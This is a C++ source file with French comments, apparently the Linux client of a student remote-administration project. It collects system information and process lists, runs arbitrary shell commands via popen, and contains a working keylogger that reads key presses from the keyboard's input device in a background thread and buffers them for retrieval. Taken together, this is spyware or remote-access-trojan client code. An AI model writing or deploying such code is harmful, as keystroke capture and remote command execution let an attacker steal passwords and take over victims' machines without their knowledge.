#ifndef _WIN32

#include "LPTF_Client_Linux.hpp"
#include <fstream>
#include <sstream>
#include <dirent.h>
#include <sys/utsname.h>
#include <unistd.h>
#include <pwd.h>
#include <fcntl.h>
#include <linux/input.h>
#include <algorithm>
#include <iostream>

// ── Constructeur par défaut ──────────────────────────────────────────────────
LPTF_Client_Linux::LPTF_Client_Linux()
    : _keylogging(false)
    , _inputFd(-1)
{}

// ── Constructeur par copie ───────────────────────────────────────────────────
// Le thread et le mutex ne peuvent pas être copiés
// On repart donc d'un état propre
LPTF_Client_Linux::LPTF_Client_Linux(const LPTF_Client_Linux& other)
    : _keylogging(false)
    , _inputFd(-1)
{
    (void)other;
}

// ── Opérateur d'affectation ──────────────────────────────────────────────────
LPTF_Client_Linux& LPTF_Client_Linux::operator=(const LPTF_Client_Linux& other)
{
    if (this != &other) {
        if (_keylogging)
            stopKeylog();
    }
    return *this;
}

// ── Destructeur ──────────────────────────────────────────────────────────────
LPTF_Client_Linux::~LPTF_Client_Linux()
{
    if (_keylogging)
        stopKeylog();
}

// ── getSysInfo() ─────────────────────────────────────────────────────────────
std::string LPTF_Client_Linux::getSysInfo()
{
    std::string result;

    // Nom de la machine
    char hostname[256];
    gethostname(hostname, sizeof(hostname));
    result += "Hostname : " + std::string(hostname) + "\n";

    // Nom de l'utilisateur courant
    struct passwd* pw = getpwuid(getuid());
    if (pw)
        result += "Username : " + std::string(pw->pw_name) + "\n";

    // Infos noyau via uname()
    struct utsname uts;
    uname(&uts);
    result += "OS       : " + std::string(uts.sysname)
            + " " + std::string(uts.release) + "\n";

    // Nom lisible de la distribution depuis /etc/os-release
    std::ifstream osRelease("/etc/os-release");
    std::string   line;
    while (std::getline(osRelease, line)) {
        if (line.find("PRETTY_NAME=") == 0) {
            std::string name = line.substr(13);
            if (!name.empty() && name.back() == '"')
                name.pop_back();
            result += "Distro   : " + name + "\n";
            break;
        }
    }

    return result;
}

// ── getProcessList() ─────────────────────────────────────────────────────────
// Parcourt /proc/ — chaque dossier numérique = un PID
std::string LPTF_Client_Linux::getProcessList()
{
    std::string result;
    DIR*        procDir = opendir("/proc");

    if (!procDir)
        return "Erreur ouverture /proc";

    struct dirent* entry;
    while ((entry = readdir(procDir)) != nullptr) {
        std::string name(entry->d_name);

        bool isPid = !name.empty() &&
                     std::all_of(name.begin(), name.end(), ::isdigit);
        if (!isPid)
            continue;

        // /proc/[PID]/comm contient le nom du processus
        std::ifstream commFile("/proc/" + name + "/comm");
        std::string   processName;
        if (std::getline(commFile, processName))
            result += name + " - " + processName + "\n";
    }

    closedir(procDir);
    return result;
}

// ── execCommand() ────────────────────────────────────────────────────────────
std::string LPTF_Client_Linux::execCommand(const std::string& cmd)
{
    std::string result;
    char        buffer[256];
    FILE*       pipe = popen(cmd.c_str(), "r");

    if (!pipe)
        return "Erreur execution commande";

    while (fgets(buffer, sizeof(buffer), pipe) != nullptr)
        result += buffer;

    pclose(pipe);
    return result;
}

// ── findKeyboardDevice() ─────────────────────────────────────────────────────
// Cherche le bon /dev/input/eventX pour le clavier
// en lisant /proc/bus/input/devices
std::string LPTF_Client_Linux::findKeyboardDevice()
{
    std::ifstream devicesFile("/proc/bus/input/devices");
    std::string   line;
    bool          isKeyboard = false;

    while (std::getline(devicesFile, line)) {
        if (line.find("keyboard") != std::string::npos ||
            line.find("Keyboard") != std::string::npos)
            isKeyboard = true;

        if (isKeyboard && line.find("H: Handlers=") != std::string::npos) {
            size_t pos = line.find("event");
            if (pos != std::string::npos) {
                std::string eventName;
                for (size_t i = pos;
                     i < line.size() && !std::isspace(line[i]);
                     i++)
                    eventName += line[i];
                return "/dev/input/" + eventName;
            }
        }

        if (line.empty())
            isKeyboard = false;
    }
    return "";
}

// ── keylogLoop() ─────────────────────────────────────────────────────────────
// S'exécute dans un thread de fond
// Lit les événements bruts depuis /dev/input/eventX
void LPTF_Client_Linux::keylogLoop()
{
    struct input_event ev;

    while (_keylogging) {
        ssize_t n = read(_inputFd, &ev, sizeof(ev));
        if (n != static_cast<ssize_t>(sizeof(ev)))
            break;

        // EV_KEY = événement clavier, value=1 = touche enfoncée
        if (ev.type == EV_KEY && ev.value == 1) {
            std::lock_guard<std::mutex> lock(_bufferMutex);
            _keylogBuffer += "[" + std::to_string(ev.code) + "]";
        }
    }
}

// ── startKeylog() ────────────────────────────────────────────────────────────
void LPTF_Client_Linux::startKeylog()
{
    std::string device = findKeyboardDevice();
    if (device.empty()) {
        std::cerr << "Peripherique clavier introuvable" << std::endl;
        return;
    }

    _inputFd = open(device.c_str(), O_RDONLY);
    if (_inputFd < 0) {
        std::cerr << "Impossible d'ouvrir " << device
                  << " (droits insuffisants ?)" << std::endl;
        return;
    }

    _keylogging   = true;
    _keylogThread = std::thread(&LPTF_Client_Linux::keylogLoop, this);
}

// ── stopKeylog() ─────────────────────────────────────────────────────────────
void LPTF_Client_Linux::stopKeylog()
{
    _keylogging = false;

    if (_inputFd >= 0) {
        close(_inputFd);
        _inputFd = -1;
    }

    if (_keylogThread.joinable())
        _keylogThread.join();
}

// ── getKeylogBuffer() ────────────────────────────────────────────────────────
std::string LPTF_Client_Linux::getKeylogBuffer()
{
    std::lock_guard<std::mutex> lock(_bufferMutex);
    std::string tmp = _keylogBuffer;
    _keylogBuffer   = "";
    return tmp;
}

// ── isKeylogging() ───────────────────────────────────────────────────────────
bool LPTF_Client_Linux::isKeylogging() const
{
    return _keylogging;
}

#endif // ifndef _WIN32